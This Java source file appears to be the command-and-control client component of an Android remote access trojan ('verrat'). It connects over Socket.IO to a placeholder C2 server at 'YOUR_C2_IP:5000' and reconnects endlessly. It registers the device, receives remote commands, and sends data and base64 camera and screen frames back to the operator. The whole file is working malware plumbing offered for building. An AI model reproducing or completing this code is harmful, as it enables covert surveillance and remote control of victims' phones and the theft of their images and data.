package com.verrat.client.utils;

import android.util.Log;
import org.json.JSONArray;
import org.json.JSONObject;
import java.net.URI;
import java.util.concurrent.TimeUnit;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;

/**
 * Wraps Socket.IO client.
 * C2_URL: change to your server address before building.
 */
public class SocketClient {

    private static final String TAG = "SocketClient";

    // ★ Set your C2 server URL here
    public static final String C2_URL = "http://YOUR_C2_IP:5000";

    public interface CommandCallback {
        void onCommand(String cmd, JSONObject args);
    }

    private Socket socket;
    private final CommandCallback callback;
    private final JSONObject      registerPayload;

    public SocketClient(String url, JSONObject registerPayload, CommandCallback callback) {
        this.registerPayload = registerPayload;
        this.callback        = callback;
        try {
            IO.Options opts = new IO.Options();
            opts.reconnection         = true;
            opts.reconnectionAttempts = Integer.MAX_VALUE;
            opts.reconnectionDelay    = 5000;
            opts.timeout              = 20000;
            socket = IO.socket(url, opts);
        } catch (Exception e) {
            Log.e(TAG, "Socket init error: " + e.getMessage());
        }
    }

    public void connect() {
        socket.on(Socket.EVENT_CONNECT, args -> {
            Log.d(TAG, "Connected to C2");
            socket.emit("register", registerPayload);
        });

        socket.on("registered", args -> {
            Log.d(TAG, "Registered: " + args[0]);
        });

        socket.on("command", args -> {
            try {
                JSONObject payload = (JSONObject) args[0];
                String     cmd     = payload.optString("cmd");
                JSONObject cmdArgs = payload.optJSONObject("args");
                if (cmdArgs == null) cmdArgs = new JSONObject();
                callback.onCommand(cmd, cmdArgs);
            } catch (Exception e) {
                Log.e(TAG, "Command parse error: " + e.getMessage());
            }
        });

        socket.on(Socket.EVENT_DISCONNECT, args ->
            Log.d(TAG, "Disconnected from C2"));

        socket.on(Socket.EVENT_CONNECT_ERROR, args ->
            Log.e(TAG, "Connect error"));

        socket.connect();

        // block this thread while connected
        while (socket.connected() || !socket.id().isEmpty()) {
            try { TimeUnit.SECONDS.sleep(5); } catch (InterruptedException ignored) {}
        }
    }

    /** Send a typed data payload to C2. */
    public void emitData(String type, Object data) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("type", type);
            payload.put("data", data);
            socket.emit("data", payload);
        } catch (Exception e) {
            Log.e(TAG, "emitData error: " + e.getMessage());
        }
    }

    /** Send a raw camera/screen frame (base64 JPEG). */
    public void emitFrame(String event, String base64Frame) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("frame", base64Frame);
            socket.emit(event, payload);
        } catch (Exception e) {
            Log.e(TAG, "emitFrame error: " + e.getMessage());
        }
    }

    public void disconnect() {
        if (socket != null) socket.disconnect();
    }

    public boolean isConnected() {
        return socket != null && socket.connected();
    }
}
